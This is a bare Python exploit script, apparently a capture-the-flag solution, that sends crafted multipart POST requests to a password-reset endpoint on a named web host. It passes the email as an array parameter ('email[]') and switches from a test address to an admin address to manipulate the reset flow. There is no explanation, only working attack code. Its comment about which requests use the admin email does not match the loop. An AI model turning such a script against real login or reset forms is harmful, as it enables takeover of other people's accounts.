import requests

# Target URL
url = "https://budapest.web.ingeniums.club/reset-password"

# Headers
headers = {
    "Host": "budapest.web.ingeniums.club",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Referer": "https://budapest.web.ingeniums.club/reset-password",
    "Content-Type": "multipart/form-data; boundary=----geckoformboundary1c895f5ff424799ed490975d7ac04edd",
    "Origin": "https://budapest.web.ingeniums.club",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "Priority": "u=0",
    "Te": "trailers",
    "Connection": "keep-alive",
}

# Payload for test email
test_email_payload = (
    "------geckoformboundary1c895f5ff424799ed490975d7ac04edd\r\n"
    'Content-Disposition: form-data; name="email[]"\r\n\r\n'
    "testt@gmail.com\r\n"
    "------geckoformboundary1c895f5ff424799ed490975d7ac04edd--\r\n"
)

# Payload for admin email
admin_email_payload = (
    "------geckoformboundary1c895f5ff424799ed490975d7ac04edd\r\n"
    'Content-Disposition: form-data; name="email[]"\r\n\r\n'
    "admin@proton.me\r\n"
    "------geckoformboundary1c895f5ff424799ed490975d7ac04edd--\r\n"
)

# Number of requests to send
num_requests = 3  # Adjust this as needed

# Send requests
for i in range(num_requests):
    try:
        # Use test email for all requests except the last one
        if i < num_requests - 2:
            payload = test_email_payload
        else:
            payload = admin_email_payload  # Use admin email in the last iteration

        response = requests.post(url, headers=headers, data=payload)
        print(f"Request {i + 1}: Status Code = {response.status_code}")
    except Exception as e:
        print(f"Request {i + 1}: Failed - {e}")